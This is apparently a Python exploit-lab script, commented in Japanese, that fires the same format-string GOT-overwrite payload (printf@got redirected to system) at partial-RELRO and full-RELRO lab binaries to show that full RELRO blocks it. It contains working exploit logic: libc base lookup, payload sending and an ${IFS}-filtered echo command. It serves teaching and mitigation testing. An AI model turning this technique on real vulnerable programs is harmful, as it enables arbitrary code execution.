"""Full RELRO なら GOT は書けない（Lv12 の陰性対照、Lv15）。

Lv7 と同じ攻撃（`%hn` で `printf@got` を `system` にする）を、**Full RELRO** の題材
（`hello_armhf_fmt_full`、`-Wl,-z,relro,-z,now`）に撃つと、GOT は起動時に読み取り専用に
されるので書けない。同じペイロードを2つの題材に撃って切り分ける:

  - `hello_armhf_fmt_lazy` … 部分 RELRO。GOT が書けて `system` が呼ばれる（Lv7 と同じ）
  - `hello_armhf_fmt_full` … Full RELRO。同じペイロードで落ちる（書けない）

「RELRO を full にする」だけで GOT 書き換えが封じられることを、同じペイロードで示す。
"""
from .common import *  # noqa: F401,F403
from .lv12_got_overwrite import build_payload, ADDR_OFF

MARKER = b"PWNED_ARMHF_LV11"
CMD = b"echo${IFS}" + MARKER


def attack(binary_name: str) -> bytes:
    """Lv7 と同じ手順で攻撃して、出力を返す。"""
    from pwn import ELF

    elf = ELF(f"./{binary_name}", checksec=False)
    got = elf.got["printf"]
    libc = libc_elf()

    io = spawn(binary_name)
    base = libc_base(io.pid)
    system = base + libc.symbols["system"]
    if not clean_addr(got) or not clean_addr(got + 2):
        io.close()
        return b""
    io.sendline(build_payload(system, got))
    time.sleep(0.4)
    try:
        io.sendline(CMD)
        time.sleep(0.5)
        out = io.recvrepeat(1.0)
    except EOFError:
        out = b""
    io.close()
    return out


def run() -> bool:
    part = attack("hello_armhf_fmt_lazy")
    if MARKER not in part:
        log.failure("部分 RELRO 側が通らない（Lv7 の前提が崩れている）")
        return False
    log.info("部分 RELRO: GOT が書けて system が実行された")

    full = attack("hello_armhf_fmt_full")
    if MARKER in full:
        log.failure("Full RELRO なのに GOT が書けてしまった")
        return False
    log.info(f"Full RELRO: 同じペイロードでは実行されない（出力 {len(full)} バイト）")

    print(MARKER.decode())
    return True
